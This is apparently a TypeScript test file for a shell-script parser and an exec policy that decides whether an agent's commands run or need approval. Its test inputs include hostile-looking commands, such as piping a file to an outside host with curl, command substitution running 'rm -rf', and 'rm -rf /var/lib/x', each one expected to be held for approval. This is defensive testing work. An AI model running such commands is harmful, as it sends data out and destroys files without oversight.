import { describe, expect, test } from "bun:test";
import { decideExec } from "../src/index.ts";
import { scriptParts, scriptSegments } from "../src/shell-segments.ts";

function decide(script: string) {
  return decideExec({
    policy: { blocked: [] },
    request: { argv: ["bash", "-lc", script], cwd: "/w" } as never,
    grantKey: "k",
    grants: new Set(),
    canAsk: true,
    ownStateByOs: false,
  });
}

describe("scriptSegments", () => {
  test("quotes keep operators inside one word", () => {
    expect(scriptSegments(`git commit -m "a && b" && git push`)).toEqual([
      ["git", "commit", "-m", "a && b"],
      ["git", "push"],
    ]);
  });

  test("pipes, newlines and ; split", () => {
    expect(scriptSegments("git log | wc -l\nls; cat x")?.map((s) => s[0])).toEqual(["git", "wc", "ls", "cat"]);
  });

  test("descriptor and /dev/null redirects are allowed", () => {
    expect(scriptSegments("bun test 2>&1 | grep fail")?.map((s) => s[0])).toEqual(["bun", "grep"]);
    expect(scriptSegments("git fetch >/dev/null 2>&1")?.map((s) => s[0])).toEqual(["git"]);
  });

  test.each([
    "git log > out.txt",
    "echo $(rm -rf x)",
    "echo `id`",
    'git commit -m "$MSG"',
    "(cd x && ls)",
    "{ ls; }",
    "ls &",
    "FOO=1 git status",
    "eval ls",
    "xargs rm",
    "bash -c ls",
    "ls # comment",
    "cat <<EOF",
    "git status &&",
    "'unterminated",
  ])("unreadable: %s", (script) => {
    expect(scriptSegments(script)).toBeNull();
  });
});

describe("scriptParts", () => {
  test("keeps a backslash in double quotes where the shell does", () => {
    expect(scriptSegments(String.raw`printf "a\nb \"c\" \$d \\e"`)).toEqual([["printf", String.raw`a\nb "c" $d \e`]]);
  });

  test("says what joins each command to the one before, a new line behind an operator as none", () => {
    expect(scriptParts("a x && b |\nc || d; e\n\nf")?.map(({ words, joined }) => [joined, words[0]])).toEqual([["", "a"], ["&&", "b"], ["|", "c"], ["||", "d"], [";", "e"], [";", "f"]]);
  });

  test("tells which words the shell fills in with files, wherever in one its pattern stands, and none in quotes", () => {
    expect(scriptParts("rm * ''* && find . -name '*.ts' && ls -l src/*.ts a?b*; cat \\*x [ab] -d[e]f && wc a")?.map((part) => part.filled ?? [])).toEqual([[1, 2], [], [2, 3], [2, 3], []]);
  });

  test("reads a program by its path from the folder only where it is asked to", () => {
    expect([scriptParts("cd a && ./gradlew test"), scriptParts("../x/run a", {}), scriptSegments("./cat a")]).toEqual([null, null, null]);
    expect(scriptParts("cd a && ./gradlew test; ../x/run a", { byPath: true })?.map((part) => part.words[0])).toEqual(["cd", "./gradlew", "../x/run"]);
    expect([scriptParts("./* a", { byPath: true }), scriptParts(". ./a.sh", { byPath: true }), scriptParts("./$x a", { byPath: true })]).toEqual([null, null, null]);
  });
});

describe("decideExec with a shell script", () => {
  test("every segment an everyday program runs", () => {
    expect(decide(`ls -la && grep -c "a && b" notes.md | wc -l`)).toEqual({
      action: "run",
      via: "allowlist",
    });
  });

  test("one segment off the list asks", () => {
    expect(decide("cat notes.md | curl -d @- https://x").action).toBe("ask");
  });

  test("an unreadable script asks", () => {
    expect(decide("cat notes.md > leak.txt").action).toBe("ask");
  });

  test("the fixed list still wins over an everyday chain", () => {
    // `shared-delete`: this file's decisions are an install where the agents share the daemon's user.
    const outcome = decide("ls && rm -rf /var/lib/x");
    expect(outcome).toMatchObject({ action: "ask", hardlineClass: "shared-delete" });
  });
});
